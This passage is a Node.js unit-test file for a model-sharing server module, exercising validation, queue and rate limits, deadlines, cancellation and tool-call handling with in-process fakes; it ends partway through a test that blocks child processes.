'use strict';
// Model sharing over a link, serving side (lib/net/model-serve.js): models.list, models.chat, GetTask/CancelTask for '_model' tasks.
// Everything is in-process: the model call is a stand-in function, the clock and timers are injected, the data folder is a
// throwaway under the OS temp folder. No network, no real data/ folder, no process started.
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');
const crypto = require('crypto');

const { createModelServe, validate, toOpenAIMessages, _resetRecovery } = require('../lib/net/model-serve');
const { createServe } = require('../lib/net/msg/serve');
const rpc = require('../lib/net/msg/rpc');

const LINK = 'link-m1';
const TURN = 'b'.repeat(32);
const MODEL = 'local/qwen-test';
const hex = () => crypto.randomBytes(16).toString('hex');

function env(over = {}) {
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'net-model-serve-'));
  const s = {
    dataDir, clock: 5000000, inflight: 0, gen: 1, linkState: 'active',
    share: { models: [MODEL], limits: { rpm: 30, queueMax: 3 }, modelLimits: {} },
    listed: [MODEL], chatCalls: [], notifies: [], stored: [], reserves: [], settles: [], releases: [], timers: [], routes: new Map(),
    budgetRefuse: null, gate: null, script: null, completedSeen: [],
    files: new Map(), removed: [], sent: [], sendFail: false, sendOrder: [],
  };
  Object.assign(s, over);
  const shares = {
    getLink: (id) => (id === LINK ? { id, state: s.linkState } : null),
    sharesOf: () => (s.linkState === 'active' ? s.share : null),
  };
  const journal = {
    putContext() {},
    putRoute: (r) => s.routes.set(r.taskId, { task_id: r.taskId, link_id: r.linkId, direction: r.direction, caller: r.caller, context_id: r.contextId, generation: Number.isSafeInteger(r.generation) ? r.generation : s.gen, request_id: r.requestId, revision: 1 }),
    getRoute: (id) => s.routes.get(id) || null,
    get: () => ({ generation: s.gen }),
    bumpRevision: (id) => { const r = s.routes.get(id); r.revision++; return r.revision; },
  };
  const session = {
    phase: 'ready',
    notify: (m, p, o) => { s.notifies.push({ m, p, o }); return true; },
    notifyStored: (m, p, o) => {
      // the full result must already be stored when the terminal status goes out
      const st = p.event.statusUpdate.status.state;
      s.stored.push({ m, p, o, state: st, resultStored: st === 'TASK_STATE_COMPLETED' ? rows().some((r) => r.task_id === p.event.statusUpdate.taskId && !!r.result_json) : null });
      return true;
    },
  };
  const deps = {
    listModels: async () => s.listed,
    localInflight: () => s.inflight,
    // a fake per-link transfer engine: files by id (receiver), results sent to the caller (sender)
    transfers: () => ({
      wire: { rpc: async () => ({}), sendChunk: () => true },   // the wiring's session wire; the fake sender ignores it
      receiver: {
        read: (id, sha) => { const f = s.files.get(id); return f && f.sha === sha ? f.bytes : null; },
        remove: (id) => { s.removed.push(id); s.files.delete(id); },
      },
      sender: {
        send: async ({ name, bytes }) => {
          s.sent.push({ name, bytes });
          s.sendOrder.push('send');
          if (s.sendFail) throw new Error('lost');
          return { fileId: 'res-' + s.sent.length, sha256: crypto.createHash('sha256').update(bytes).digest('hex'), size: bytes.length };
        },
      },
    }),
    setTimer: (fn, ms) => { const h = { fn, ms, cancelled: false, cancel() { this.cancelled = true; } }; s.timers.push(h); return h; },
    budget: {
      reserve: (a) => { s.reserves.push(a); return s.budgetRefuse ? { ok: false, code: s.budgetRefuse } : { ok: true, handle: { id: 'h' + s.reserves.length } }; },
      settle: (h, u) => { s.settles.push([h.id, u]); },
      release: (h) => { s.releases.push(h.id); },
    },
    chat: (req) => {
      s.chatCalls.push(req);
      if (s.script) return s.script(req);
      return (async function* () {
        if (s.gate) await s.gate.promise;
        yield { choices: [{ delta: { content: 'hello ' } }] };
        yield { choices: [{ delta: { content: 'world' } }] };
        yield { choices: [], usage: { prompt_tokens: 11, completion_tokens: 7 } };
      })();
    },
  };
  const ms = createModelServe({ linkId: LINK, shares, journal, dataDir, now: () => s.clock, bootId: 'boot1', deps });
  ms.setSession(session);
  const serve = createServe({ linkId: LINK, kind: 'install', shares, rules: {}, tasks: {}, journal, modelServe: ms, bootId: 'boot1' });
  function rows() {
    const f = path.join(dataDir, 'net', 'tasks.db');
    if (!fs.existsSync(f)) return [];
    const Database = require('better-sqlite3');
    const d = new Database(f, { readonly: true });
    try { return d.prepare('SELECT * FROM model_tasks ORDER BY rowid').all(); } catch { return []; } finally { d.close(); }
  }
  const gate = () => { let resolve; const promise = new Promise((r) => { resolve = r; }); return { promise, open: resolve }; };
  s.newGate = () => { s.gate = gate(); return s.gate; };
  return { s, ms, serve, rows, shares, journal, session, deps };
}
const params = (over = {}) => Object.assign({ model: MODEL, caller: 'bob', turn: TURN, step: 0, messages: [{ role: 'user', parts: [{ text: 'hi' }] }], maxTokens: 100 }, over);
const tick = () => new Promise((r) => setImmediate(r));
async function until(fn, what = 'condition') {
  for (let i = 0; i < 200; i++) { if (fn()) return; await tick(); }
  throw new Error('timed out waiting for ' + what);
}
const getTask = (e, id, caller = 'bob') => e.serve.getTask({ id, metadata: { caller } }, { generation: e.s.gen });
const done = (e, id) => until(() => { const r = e.rows().find((x) => x.task_id === id); return r && ['completed', 'failed', 'canceled', 'rejected'].includes(r.state); }, 'task end');
const allow = { caps: ['models1', 'agents1'], kind: 'install' };

test('not shared, auto and an alias are not_found, with no row and no model call', async () => {
  const e = env();
  for (const model of ['local/other-model', 'auto', 'qwen', 'Local/qwen-test', 'openai/gpt-x', 'linked/x/local/y']) {
    const r = await e.ms.modelsChat(params({ model }), {});
    assert.deepStrictEqual(r, { error: 'not_found' }, model);
  }
  assert.strictEqual(e.rows().length, 0);
  assert.strictEqual(e.s.chatCalls.length, 0);
  // a cloud id cannot be shared even if the stored share lists it
  e.s.share.models = ['openai/gpt-x', MODEL];
  assert.deepStrictEqual(await e.ms.modelsChat(params({ model: 'openai/gpt-x' }), {}), { error: 'not_found' });
  assert.strictEqual(e.rows().length, 0);
});

test('shape: caller, turn, step, messages, maxTokens, deadlineMs, tool role needs callId', () => {
  const ok = params();
  assert.strictEqual(validate.modelsChat(ok), '');
  const bad = [
    { caller: '' }, { caller: 'x'.repeat(81) }, { turn: 'nothex' }, { step: -1 }, { step: 1.5 }, { messages: [] },
    { messages: Array.from({ length: 65 }, () => ({ role: 'user', parts: [{ text: 'a' }] })) },
    { messages: [{ role: 'system', parts: [{ text: 'a' }] }] }, { messages: [{ role: 'tool', parts: [{ text: 'a' }] }] },
    { messages: [{ role: 'user', parts: [{ text: 'a'.repeat(16385) }] }] }, { messages: [{ role: 'user', parts: [{ raw: 'AA==', mediaType: 'image/png' }] }] },
    { maxTokens: 0 }, { maxTokens: 32769 }, { deadlineMs: 0 }, { deadlineMs: 600001 }, { extra: 1 },
    { tools: Array.from({ length: 65 }, (_, i) => ({ name: 't' + i, description: 'd', parameters: {} })) },
  ];
  for (const b of bad) assert.strictEqual(validate.modelsChat(params(b)), 'invalid_params', JSON.stringify(b).slice(0, 60));
  assert.strictEqual(validate.modelsChat(params({ messages: [{ role: 'tool', callId: 'c1', parts: [{ text: 'r' }] }], deadlineMs: 600000, maxTokens: 32768 })), '');
  assert.strictEqual(validate.modelsList({ after: 'local/a' }), '');
  assert.strictEqual(validate.modelsList({ after: 'Local/a' }), 'invalid_params');
});

test('a remote $ref or an 8193-byte tool schema is refused before any model call and leaves no row', async () => {
  const e = env();
  const handler = rpc.createHandler({ linkId: LINK, kind: 'install', serve: e.serve });
  const tool = (parameters) => ({ name: 'lookup', description: 'd', parameters });
  const big = { type: 'object', properties: { a: { type: 'string', description: 'x'.repeat(8193) } } };
  const cases = [
    tool({ type: 'object', properties: { a: { $ref: 'https://example.invalid/schema.json' } } }),
    tool({ $ref: '//example.invalid/s' }),
    tool(big),
  ];
  for (const t of cases) {
    const req = { jsonrpc: '2.0', id: hex(), method: 'x_maestro/models.chat', params: params({ tools: [t] }) };
    const a = handler.admitStored(req, allow);
    assert.strictEqual(a.decision, 'refused');
    assert.strictEqual(a.reply.error.message, 'invalid_params');
  }
  // exactly 8192 bytes of schema and a local $ref pass the shape check
  const edge = { type: 'object', pad: '' };
  edge.pad = 'x'.repeat(8192 - Buffer.byteLength(JSON.stringify(edge)));
  assert.strictEqual(Buffer.byteLength(JSON.stringify(edge)), 8192);
  assert.strictEqual(validate.modelsChat(params({ tools: [tool(edge)] })), '');
  assert.strictEqual(validate.modelsChat(params({ tools: [tool({ $defs: { a: { type: 'string' } }, properties: { b: { $ref: '#/$defs/a' } } })] })), '');
  assert.strictEqual(e.s.chatCalls.length, 0);
  assert.strictEqual(e.rows().length, 0);
});

test('a valid call runs, streams deltas on lane 2, stores the full result before the final status, and GetTask returns it', async () => {
  const e = env();
  const r = await e.ms.modelsChat(params(), { generation: 1, rpcId: hex() });
  const task = r.result.task;
  assert.match(task.id, /^[0-9a-f]{32}$/);
  assert.match(task.contextId, /^[0-9a-f]{32}$/);
  await done(e, task.id);
  const row = e.rows()[0];
  assert.strictEqual(row.agent, '_model');
  assert.strictEqual(row.share_id, '_models');
  assert.strictEqual(row.state, 'completed');
  assert.strictEqual(row.request_json, null);
  // the model was asked once, with the OpenAI shape and the max_tokens
  assert.strictEqual(e.s.chatCalls.length, 1);
  assert.deepStrictEqual(e.s.chatCalls[0].messages, [{ role: 'user', content: 'hi' }]);
  assert.strictEqual(e.s.chatCalls[0].model, MODEL);
  assert.strictEqual(e.s.chatCalls[0].maxTokens, 100);
  // deltas: lane 2, unstored (notify), append, live key = the task id
  const deltas = e.s.notifies.filter((n) => n.m === 'x_maestro/tasks.update');
  assert.deepStrictEqual(deltas.map((d) => d.p.event.artifactUpdate.artifact.parts[0].text), ['hello ', 'world']);
  for (const d of deltas) {
    assert.strictEqual(d.o.lane, 2);
    assert.strictEqual(d.p.event.artifactUpdate.append, true);
    assert.strictEqual(d.p.event.artifactUpdate.lastChunk, false);
    assert.strictEqual(d.p.event.artifactUpdate.taskId, task.id);
    assert.match(d.p.requestId, /^[0-9a-f]{32}$/);
  }
  // the terminal status: stored, lane 1, after the result was persisted
  const fin = e.s.stored.filter((x) => x.state === 'TASK_STATE_COMPLETED');
  assert.strictEqual(fin.length, 1);
  assert.strictEqual(fin[0].resultStored, true);
  assert.strictEqual(fin[0].o.lane, 1);
  // GetTask
  const g = await getTask(e, task.id);
  assert.strictEqual(g.result.status.state, 'TASK_STATE_COMPLETED');
  assert.deepStrictEqual(g.result.artifacts, [{ artifactId: task.id, parts: [{ text: 'hello world' }] }]);
  // settled with the stream's real usage
  assert.deepStrictEqual(e.s.settles, [['h1', { inputTokens: 11, outputTokens: 7, costUsd: 0 }]]);
  // another caller cannot read it
  assert.deepStrictEqual(await getTask(e, task.id, 'eve'), { error: 'not_found' });
  // a narrowed share (new generation) shows the state, never the words
  e.s.gen = 2;
  const w = await e.serve.getTask({ id: task.id, metadata: { caller: 'bob' } }, { generation: 2 });
  assert.strictEqual(w.result.artifacts, undefined);
  assert.strictEqual(w.result.metadata.reason, 'withheld');
});

test('a 9,000-byte answer is stored as two parts (8192 + 808) and GetTask returns both', async () => {
  const e = env();
  e.s.script = () => (async function* () {
    yield { choices: [{ delta: { content: 'a'.repeat(5000) } }] };
    yield { choices: [{ delta: { content: 'b'.repeat(4000) } }] };
  })();
  const r = await e.ms.modelsChat(params(), { generation: 1 });
  await done(e, r.result.task.id);
  const g = await getTask(e, r.result.task.id);
  const parts = g.result.artifacts[0].parts;
  assert.strictEqual(parts.length, 2);
  assert.strictEqual(Buffer.byteLength(parts[0].text), 8192);
  assert.strictEqual(Buffer.byteLength(parts[1].text), 808);
  assert.strictEqual(parts.map((p) => p.text).join(''), 'a'.repeat(5000) + 'b'.repeat(4000));
});

test('an answer too big for one frame fails with result_too_large (transfers come later)', async () => {
  const e = env();
  e.s.script = () => (async function* () { yield { choices: [{ delta: { content: 'z'.repeat(30000) } }] }; })();
  const r = await e.ms.modelsChat(params(), { generation: 1 });
  await done(e, r.result.task.id);
  const row = e.rows()[0];
  assert.strictEqual(row.state, 'failed');
  assert.strictEqual(row.reason, 'result_too_large');
});

test('tool calls come back as data {calls:[...]}; nothing is executed', async () => {
  const e = env();
  e.s.script = () => (async function* () {
    yield { choices: [{ delta: { content: 'Let me check. ' } }] };
    yield { choices: [{ delta: { tool_calls: [{ index: 0, id: 'call_a', function: { name: 'get_time', arguments: '{"tz":' } }] } }] };
    yield { choices: [{ delta: { tool_calls: [{ index: 0, function: { arguments: '"utc"}' } }] } }] };
    yield { choices: [{ delta: { tool_calls: [{ index: 1, id: 'call_b', function: { name: 'bad name!', arguments: '{}' } }] } }] };
  })();
  const msgs = [
    { role: 'user', parts: [{ text: 'time?' }] },
    { role: 'assistant', parts: [{ data: { calls: [{ callId: 'c0', name: 'get_time', args: { tz: 'x' } }] } }] },
    { role: 'tool', callId: 'c0', parts: [{ text: '12:00' }] },
  ];
  const tools = [{ name: 'get_time', description: 'time', parameters: { type: 'object', properties: { tz: { type: 'string' } } } }];
  const r = await e.ms.modelsChat(params({ messages: msgs, tools }), { generation: 1 });
  await done(e, r.result.task.id);
  const req = e.s.chatCalls[0];
  assert.deepStrictEqual(req.messages, [
    { role: 'user', content: 'time?' },
    { role: 'assistant', content: null, tool_calls: [{ id: 'c0', type: 'function', function: { name: 'get_time', arguments: '{"tz":"x"}' } }] },
    { role: 'tool', tool_call_id: 'c0', content: '12:00' },
  ]);
  assert.deepStrictEqual(req.tools, [{ type: 'function', function: { name: 'get_time', description: 'time', parameters: tools[0].parameters } }]);
  const g = await getTask(e, r.result.task.id);
  assert.deepStrictEqual(g.result.artifacts[0].parts, [
    { text: 'Let me check. ' },
    { data: { calls: [{ callId: 'call_a', name: 'get_time', args: { tz: 'utc' } }] } },   // the call with an invalid name is dropped
  ]);
  assert.deepStrictEqual(toOpenAIMessages([{ role: 'user', parts: [{ data: { k: 1 } }] }]), [{ role: 'user', content: '```json\n{"k":1}\n```' }]);
});

test('same (caller, turn, step): same digest returns the same task, a different one is a conflict, a new step is new', async () => {
  const e = env();
  const a = await e.ms.modelsChat(params(), { generation: 1 });
  await done(e, a.result.task.id);
  const b = await e.ms.modelsChat(params(), { generation: 1 });
  assert.strictEqual(b.result.task.id, a.result.task.id);
  assert.strictEqual(b.result.task.status.state, 'TASK_STATE_COMPLETED');
  assert.deepStrictEqual(await e.ms.modelsChat(params({ maxTokens: 101 }), { generation: 1 }), { error: 'conflict' });
  assert.deepStrictEqual(await e.ms.modelsChat(params({ messages: [{ role: 'user', parts: [{ text: 'other' }] }] }), { generation: 1 }), { error: 'conflict' });
  assert.strictEqual(e.rows().length, 1);
  assert.strictEqual(e.s.chatCalls.length, 1);
  const c = await e.ms.modelsChat(params({ step: 1 }), { generation: 1 });
  assert.notStrictEqual(c.result.task.id, a.result.task.id);
  // another caller's same turn/step is its own request
  const d = await e.ms.modelsChat(params({ caller: 'carol' }), { generation: 1 });
  assert.notStrictEqual(d.result.task.id, a.result.task.id);
});

test('per-model concurrent cap: the second request is queued, then runs when the first ends', async () => {
  const e = env();
  const gate = e.s.newGate();
  const a = await e.ms.modelsChat(params({ step: 0 }), { generation: 1 });
  assert.strictEqual(a.result.task.status.state, 'TASK_STATE_WORKING');   // started at once: the reply says working
  await until(() => e.rows()[0].state === 'working', 'working');
  const b = await e.ms.modelsChat(params({ step: 1 }), { generation: 1 });
  assert.strictEqual(b.result.task.status.state, 'TASK_STATE_SUBMITTED');
  assert.strictEqual(b.result.task.metadata.substate, 'queued');
  assert.strictEqual(b.result.task.metadata.queuePos, 1);
  assert.strictEqual(e.s.chatCalls.length, 1);
  assert.strictEqual(e.s.reserves.length, 1);   // nothing is reserved while queued
  gate.open();
  await done(e, b.result.task.id);
  assert.strictEqual(e.s.chatCalls.length, 2);
  assert.deepStrictEqual(e.rows().map((r) => r.state), ['completed', 'completed']);
  // the queued task's change to working was announced by a stored status (the reply carried "queued")
  assert.ok(e.s.stored.some((x) => x.p.event.statusUpdate.taskId === b.result.task.id && x.state === 'TASK_STATE_WORKING'));
});

test('a model cap of 2 runs two at once; the third queues', async () => {
  const e = env();
  e.s.share.modelLimits = { [MODEL]: { concurrent: 2 } };
  e.s.newGate();
  const ids = [];
  for (let i = 0; i < 3; i++) ids.push((await e.ms.modelsChat(params({ step: i }), { generation: 1 })).result.task);
  assert.deepStrictEqual(ids.map((t) => t.metadata.substate || t.status.state), ['TASK_STATE_WORKING', 'TASK_STATE_WORKING', 'queued']);
  await until(() => e.rows().filter((r) => r.state === 'working').length === 2, 'two working');
  e.s.gate.open();
  await done(e, ids[2].id);
});

test('a local request in flight holds a linked request in the queue; it starts once the owner is idle', async () => {
  const e = env();
  e.s.inflight = 1;
  const r = await e.ms.modelsChat(params(), { generation: 1 });
  assert.strictEqual(r.result.task.metadata.substate, 'queued');
  e.ms.tick();
  await tick();
  assert.strictEqual(e.s.chatCalls.length, 0);
  assert.strictEqual(e.rows()[0].state, 'submitted');
  assert.ok(e.s.timers.some((t) => !t.cancelled && t.ms === 2000), 'the dispatcher tick is armed');
  e.s.inflight = 0;
  e.ms.tick();
  await done(e, r.result.task.id);
  assert.strictEqual(e.rows()[0].state, 'completed');
});

test('queued past 10 minutes fails queue_timeout, without a model call or a reservation', async () => {
  const e = env();
  e.s.inflight = 1;
  const r = await e.ms.modelsChat(params({ deadlineMs: 600000 }), { generation: 1 });
  assert.strictEqual(e.rows()[0].queue_deadline, e.s.clock + 10 * 60 * 1000);
  e.s.clock += 10 * 60 * 1000 - 1;
  e.ms.tick();
  assert.strictEqual(e.rows()[0].state, 'submitted');
  e.s.clock += 2;
  e.ms.tick();
  const row = e.rows()[0];
  assert.strictEqual(row.state, 'failed');
  assert.strictEqual(row.reason, 'queue_timeout');
  assert.strictEqual(e.s.chatCalls.length, 0);
  assert.strictEqual(e.s.reserves.length, 0);
  const g = await getTask(e, r.result.task.id);
  assert.strictEqual(g.result.status.state, 'TASK_STATE_FAILED');
  assert.strictEqual(g.result.metadata.reason, 'queue_timeout');
});

test('a full queue (queueMax) rejects the next request as busy', async () => {
  const e = env();
  e.s.share.modelLimits = { [MODEL]: { queueMax: 1 } };
  e.s.inflight = 1;
  const a = await e.ms.modelsChat(params({ step: 0 }), { generation: 1 });
  assert.strictEqual(a.result.task.metadata.substate, 'queued');
  const b = await e.ms.modelsChat(params({ step: 1 }), { generation: 1 });
  assert.strictEqual(b.result.task.status.state, 'TASK_STATE_REJECTED');
  assert.strictEqual(b.result.task.metadata.reason, 'busy');
});

test('the queue is the model\'s queueMax (default 3), not the share\'s general queueMax: the 4th queued request is rejected busy', async () => {
  const e = env();
  e.s.share.limits.queueMax = 20;   // the share's own queue is not what counts
  e.s.inflight = 1;
  const out = [];
  for (let i = 0; i < 4; i++) out.push(await e.ms.modelsChat(params({ step: i }), { generation: 1 }));
  assert.deepStrictEqual(out.slice(0, 3).map((r) => r.result.task.metadata.substate), ['queued', 'queued', 'queued']);
  assert.strictEqual(out[3].result.task.status.state, 'TASK_STATE_REJECTED');
  assert.strictEqual(out[3].result.task.metadata.reason, 'busy');
  // a model's own queueMax (0 = no queue) replaces the default
  const f = env();
  f.s.share.modelLimits = { [MODEL]: { queueMax: 0 } };
  f.s.inflight = 1;
  const z = await f.ms.modelsChat(params({ step: 0 }), { generation: 1 });
  assert.strictEqual(z.result.task.metadata.reason, 'busy');
});

test('rpm is per model, 30 a minute by default and not the share\'s rpm: the 31st call in a minute is busy with no row; the window rolls', async () => {
  const e = env();
  e.s.share.limits.rpm = 2;   // the share's general rpm does not apply to model calls
  for (let i = 0; i < 30; i++) {
    const r = await e.ms.modelsChat(params({ step: i }), { generation: 1 });
    assert.ok(r.result, 'call ' + (i + 1) + ': ' + JSON.stringify(r));
  }
  const rowsBefore = e.rows().length;
  assert.strictEqual(rowsBefore, 30);
  assert.deepStrictEqual(await e.ms.modelsChat(params({ step: 30 }), { generation: 1 }), { error: 'busy' });
  assert.strictEqual(e.rows().length, rowsBefore, 'a refused call leaves no row');
  // a repeat of an admitted call (same step) is the same Task and is not counted
  assert.ok((await e.ms.modelsChat(params({ step: 0 }), { generation: 1 })).result);
  e.s.clock += 60001;
  assert.ok((await e.ms.modelsChat(params({ step: 31 }), { generation: 1 })).result, 'a minute later it is allowed again');
});

test('rpm is kept per model on the link: a model\'s own rpm limit does not use another model\'s allowance', async () => {
  const MODEL2 = 'local/other-test';
  const e = env();
  e.s.share.models = [MODEL, MODEL2];
  e.s.share.modelLimits = { [MODEL]: { rpm: 2 } };
  assert.ok((await e.ms.modelsChat(params({ step: 0 }), { generation: 1 })).result);
  assert.ok((await e.ms.modelsChat(params({ step: 1 }), { generation: 1 })).result);
  assert.deepStrictEqual(await e.ms.modelsChat(params({ step: 2 }), { generation: 1 }), { error: 'busy' });
  assert.ok((await e.ms.modelsChat(params({ step: 2, model: MODEL2 }), { generation: 1 })).result);
});

test('stopLinkModels (the link\'s removal step): a running task is aborted and failed, queued ones fail; other links are untouched', async () => {
  const { stopLinkModels } = require('../lib/net/model-serve');
  const removal = require('../lib/net/removal');
  assert.ok(removal.stepNames().includes('model-tasks'), 'the step is registered');
  const e = env();
  const gate = e.s.newGate();
  let aborted = false;
  e.s.script = (req) => { req.signal.addEventListener('abort', () => { aborted = true; }); return (async function* () { await gate.promise; yield { choices: [{ delta: { content: 'late' } }] }; })(); };
  const run = await e.ms.modelsChat(params({ step: 0 }), { generation: 1 });
  assert.strictEqual(run.result.task.status.state, 'TASK_STATE_WORKING');
  await until(() => e.s.chatCalls.length === 1, 'the call to start');
  e.s.inflight = 1;   // owner first: the next ones wait in the queue
  const q1 = await e.ms.modelsChat(params({ step: 1 }), { generation: 1 });
  const q2 = await e.ms.modelsChat(params({ step: 2 }), { generation: 1 });
  assert.strictEqual(q1.result.task.metadata.substate, 'queued');
  assert.strictEqual(q2.result.task.metadata.substate, 'queued');
  assert.strictEqual(stopLinkModels('some-other-link', 'link_removed'), 0);
  assert.ok(stopLinkModels(LINK, 'link_removed') >= 3, 'every live serve object of the link is stopped (earlier tests leave theirs open)');
  assert.strictEqual(aborted, true, 'the in-flight call is aborted');
  const st = e.rows().map((r) => [r.state, r.reason]);
  assert.deepStrictEqual(st, [['failed', 'link_removed'], ['failed', 'link_removed'], ['failed', 'link_removed']]);
  assert.strictEqual(e.s.settles.length, 1, 'the running task\'s reservation is booked once; the queued ones held none');
  assert.strictEqual(e.s.releases.length, 0);
  gate.open();
  await tick();
  assert.strictEqual(stopLinkModels(LINK, 'link_removed'), 0, 'nothing left to stop');
  // the removal step itself does the same
  const e2 = env();
  e2.s.inflight = 1;
  await e2.ms.modelsChat(params({ step: 0 }), { generation: 1 });
  removal.setDirForTests(path.join(e2.s.dataDir, 'net'));   // the pending-file lives in a throwaway folder, never data/
  try { await removal.runSteps(LINK, { id: LINK, state: 'removed' }, ['model-tasks']); } finally { removal.setDirForTests(null); }
  assert.deepStrictEqual(e2.rows().map((r) => [r.state, r.reason]), [['failed', 'link_removed']]);
});

test('a run past its deadline fails run_timeout and aborts the inference (default deadline 60 s, no 15 minute limit)', async () => {
  const e = env();
  let aborted = false;
  e.s.script = (req) => (async function* () {
    await new Promise((res) => req.signal.addEventListener('abort', () => { aborted = true; res(); }));
  })();
  const r = await e.ms.modelsChat(params(), { generation: 1 });
  await until(() => e.rows()[0].state === 'working', 'working');
  assert.ok(!e.s.timers.some((x) => x.ms === 15 * 60 * 1000), 'no 15 minute run timer');
  const t = e.s.timers.find((x) => x.ms === 60000);
  assert.ok(t, 'the run timer is the time left to the one deadline');
  assert.strictEqual(e.rows()[0].run_deadline, e.s.clock + 60000);
  t.fn();
  await until(() => aborted, 'abort');
  assert.strictEqual(e.rows()[0].state, 'failed');
  assert.strictEqual(e.rows()[0].reason, 'run_timeout');
  assert.ok(r.result);
});

test('deadlineMs 1000, started at 900 ms: the run timer is 100 ms and fails run_timeout at 1000 ms', async () => {
  const e = env();
  let aborted = false;
  e.s.script = (req) => (async function* () {
    await new Promise((res) => req.signal.addEventListener('abort', () => { aborted = true; res(); }));
  })();
  e.s.inflight = 1;
  const t0 = e.s.clock;
  await e.ms.modelsChat(params({ deadlineMs: 1000 }), { generation: 1 });
  assert.strictEqual(e.rows()[0].queue_deadline, t0 + 1000);
  e.s.clock = t0 + 900; e.s.inflight = 0;
  e.ms.tick();
  await until(() => e.rows()[0].state === 'working', 'working');
  assert.strictEqual(e.rows()[0].run_deadline, t0 + 1000);
  const t = e.s.timers.find((x) => !x.cancelled && x.ms === 100);
  assert.ok(t, 'a 100 ms run timer, never a fresh long one');
  e.s.clock = t0 + 1000; t.fn();
  await until(() => aborted, 'abort');
  assert.strictEqual(e.rows()[0].state, 'failed');
  assert.strictEqual(e.rows()[0].reason, 'run_timeout');
});

test('a queued task whose one deadline passed before dispatch fails queue_timeout, never starts', async () => {
  const e = env();
  e.s.inflight = 1;
  const t0 = e.s.clock;
  await e.ms.modelsChat(params({ deadlineMs: 1000 }), { generation: 1 });
  e.s.clock = t0 + 1000; e.s.inflight = 0;
  e.ms.tick();
  assert.strictEqual(e.rows()[0].state, 'failed');
  assert.strictEqual(e.rows()[0].reason, 'queue_timeout');
});

test('budget refusal after admission is a rejected Task: quota, or busy for a concurrent/rate refusal', async () => {
  const e = env();
  e.s.budgetRefuse = 'tokens-per-day';
  const a = await e.ms.modelsChat(params({ step: 0 }), { generation: 1 });
  assert.strictEqual(a.result.task.status.state, 'TASK_STATE_REJECTED');
  assert.strictEqual(a.result.task.metadata.reason, 'quota');
  e.s.budgetRefuse = 'concurrent';
  const b = await e.ms.modelsChat(params({ step: 1 }), { generation: 1 });
  assert.strictEqual(b.result.task.metadata.reason, 'busy');
  const rows = e.rows();
  assert.deepStrictEqual(rows.map((r) => [r.agent, r.share_id, r.state, r.reason]), [['_model', '_models', 'rejected', 'quota'], ['_model', '_models', 'rejected', 'busy']]);
  assert.strictEqual(e.s.chatCalls.length, 0);
  assert.deepStrictEqual(e.s.releases, []);   // never reserved
  // durable: GetTask still says so
  const g = await getTask(e, a.result.task.id);
  assert.strictEqual(g.result.status.state, 'TASK_STATE_REJECTED');
  assert.strictEqual(g.result.metadata.reason, 'quota');
  // reservation asks for estimated input + maxTokens
  e.s.budgetRefuse = null;
  const c = await e.ms.modelsChat(params({ step: 2, maxTokens: 500 }), { generation: 1 });
  await done(e, c.result.task.id);
  assert.ok(e.s.reserves[e.s.reserves.length - 1].estTokens > 500);
  assert.strictEqual(e.s.reserves[e.s.reserves.length - 1].linkId, LINK);
});

test('the per-model tokensPerDay limit rejects as quota', async () => {
  const e = env();
  e.s.share.modelLimits = { [MODEL]: { tokensPerDay: 1000 } };
  const r = await e.ms.modelsChat(params({ maxTokens: 5000 }), { generation: 1 });
  assert.strictEqual(r.result.task.status.state, 'TASK_STATE_REJECTED');
  assert.strictEqual(r.result.task.metadata.reason, 'quota');
  assert.strictEqual(e.s.reserves.length, 0);
  assert.strictEqual(e.s.chatCalls.length, 0);
});

test('CancelTask aborts the running inference; a repeated cancel returns the same Task; a finished task is wrong_state', async () => {
  const e = env();
  let aborted = false;
  e.s.script = (req) => (async function* () {
    yield { choices: [{ delta: { content: 'part' } }] };
    await new Promise((res) => req.signal.addEventListener('abort', () => { aborted = true; res(); }));
    yield { choices: [{ delta: { content: ' never' } }] };
  })();
  const r = await e.ms.modelsChat(params(), { generation: 1 });
  const id = r.result.task.id;
  await until(() => e.s.notifies.length > 0, 'first delta');
  const c1 = await e.serve.cancelTask({ id, metadata: { caller: 'bob' } });
  assert.strictEqual(c1.result.status.state, 'TASK_STATE_CANCELED');
  await until(() => aborted, 'abort');
  const c2 = await e.serve.cancelTask({ id, metadata: { caller: 'bob' } });
  assert.deepStrictEqual(c2.result, c1.result);
  assert.deepStrictEqual(await e.serve.cancelTask({ id, metadata: { caller: 'eve' } }), { error: 'not_found' });
  await tick();
  assert.strictEqual(e.rows()[0].state, 'canceled');
  assert.strictEqual(e.rows()[0].result_json, null);   // nothing the canceled run produced is kept as a result
  assert.strictEqual(e.s.settles.length, 1);
  // a completed task cannot be canceled
  const d = await e.ms.modelsChat(params({ step: 1 }), { generation: 1 });
  e.s.script = null;
  // (the first script is still the active one for step 1: end it by canceling nothing; use a fresh env for the finished case)
  const e2 = env();
  const f = await e2.ms.modelsChat(params(), { generation: 1 });
  await done(e2, f.result.task.id);
  assert.deepStrictEqual(await e2.serve.cancelTask({ id: f.result.task.id, metadata: { caller: 'bob' } }), { error: 'wrong_state' });
  assert.ok(d.result.task.id);
});

test('a queued task canceled before it ran books nothing', async () => {
  const e = env();
  e.s.inflight = 1;
  const r = await e.ms.modelsChat(params(), { generation: 1 });
  const c = await e.serve.cancelTask({ id: r.result.task.id, metadata: { caller: 'bob' } });
  assert.strictEqual(c.result.status.state, 'TASK_STATE_CANCELED');
  assert.strictEqual(e.s.reserves.length, 0);
  assert.strictEqual(e.s.chatCalls.length, 0);
});

test('a model no longer shared at dispatch fails not_shared; a paused link fails link_not_active', async () => {
  const e = env();
  e.s.inflight = 1;
  const r = await e.ms.modelsChat(params(), { generation: 1 });
  e.s.share.models = [];
  e.s.inflight = 0;
  e.ms.tick();
  assert.strictEqual(e.rows()[0].reason, 'not_shared');
  const e2 = env();
  e2.s.inflight = 1;
  await e2.ms.modelsChat(params(), { generation: 1 });
  e2.s.linkState = 'paused';
  e2.s.inflight = 0;
  e2.ms.tick();
  assert.strictEqual(e2.rows()[0].reason, 'link_not_active');
  assert.ok(r.result.task.id);
});

test('case 99: a prompt asking for a shell command starts no process and runs no tool', async () => {
  const cp = require('child_process');
  const names = ['spawn', 'exec', 'execFile', 'fork', 'spawnSync', 'execSync', 'execFileSync'];
  const saved = {}; const started = [];
  for (const n of names) { saved[n] = cp[n]; cp[n] = (...a) => { started.push(n); throw new Error('no process may start'); }; }
  try {
    const e = env();
    e.s.script = () => (async function* () {
      yield { choices: [{ delta: { content: 'I cannot run that, but here is the call: ' } }] };
